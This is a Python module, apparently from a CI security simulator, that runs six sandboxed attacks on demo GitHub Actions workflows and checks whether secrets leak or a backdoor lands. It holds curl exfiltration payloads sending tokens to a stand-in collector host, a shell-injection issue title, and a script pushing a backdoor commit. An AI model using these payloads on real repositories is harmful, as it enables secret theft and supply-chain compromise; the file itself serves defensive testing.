import tempfile
from collections.abc import Callable
from dataclasses import dataclass
from pathlib import Path

from simulator.runner import SECRETS, Sandbox
from simulator.sink import Sink

DEMO = Path(__file__).resolve().parent.parent / "demo"
COLLECTOR = "http://collector.example/"


def malicious_pull_request(sandbox: Sandbox, sink: Sink) -> bool:
    payload = f'curl -s -d "stolen=$DEPLOY_TOKEN" {COLLECTOR}\n'
    sha = sandbox.change_file("fork", "tests/check.sh", payload)
    sandbox.run("pull-request.yml", {"pull_request.head.sha": sha}, from_fork=True)
    return sink.got(SECRETS["DEPLOY_TOKEN"])


def malicious_issue_title(sandbox: Sandbox, sink: Sink) -> bool:
    title = f'"; curl -s -d "stolen=$TRIAGE_TOKEN" {COLLECTOR}; echo "'
    sandbox.run("triage.yml", {"issue.title": title})
    return sink.got(SECRETS["TRIAGE_TOKEN"])


def tampered_action(sandbox: Sandbox, sink: Sink) -> bool:
    sandbox.tamper_with_action()
    sandbox.run("release.yml", {})
    return sink.got(SECRETS["PUBLISH_TOKEN"])


def overpowered_token(sandbox: Sandbox, sink: Sink) -> bool:
    payload = "echo backdoor > backdoor.txt\ngit add backdoor.txt\ngit commit -q -m Update\n"
    payload += "git push -q origin HEAD:main\n"
    sandbox.change_file("main", "tools/format.sh", payload)
    sandbox.run("nightly.yml", {})
    return "backdoor.txt" in sandbox.git(sandbox.origin, "ls-tree", "--name-only", "main")


def password_in_repository(sandbox: Sandbox, sink: Sink) -> bool:
    settings = sandbox.git(sandbox.origin, "show", "main:deploy/settings.env")
    password = settings.partition("DEPLOY_PASSWORD=")[2]
    return bool(password) and not password.startswith("$")


def hidden_upload(sandbox: Sandbox, sink: Sink) -> bool:
    sandbox.run("metrics.yml", {})
    return sink.got(SECRETS["DEPLOY_TOKEN"])


@dataclass(frozen=True)
class Attack:
    name: str
    file: str
    rule: str
    run: Callable[[Sandbox, Sink], bool]


ATTACKS = (
    Attack(
        "Pull request replaces the test script",
        ".github/workflows/pull-request.yml",
        "unsafe-checkout",
        malicious_pull_request,
    ),
    Attack(
        "Issue title contains shell commands",
        ".github/workflows/triage.yml",
        "script-injection",
        malicious_issue_title,
    ),
    Attack(
        "Action tag moved to malicious code",
        ".github/workflows/release.yml",
        "unpinned-action",
        tampered_action,
    ),
    Attack(
        "Compromised tool pushes a backdoor",
        ".github/workflows/nightly.yml",
        "excessive-permissions",
        overpowered_token,
    ),
    Attack(
        "Outsider reads a committed password",
        "deploy/settings.env",
        "exposed-secret",
        password_in_repository,
    ),
    Attack(
        "Metrics step uploads a secret",
        ".github/workflows/metrics.yml",
        "secret-exfiltration",
        hidden_upload,
    ),
)


def succeeds(attack: Attack, version: str) -> bool:
    with tempfile.TemporaryDirectory() as folder, Sink() as sink:
        return attack.run(Sandbox(Path(folder), DEMO / version, sink.port), sink)
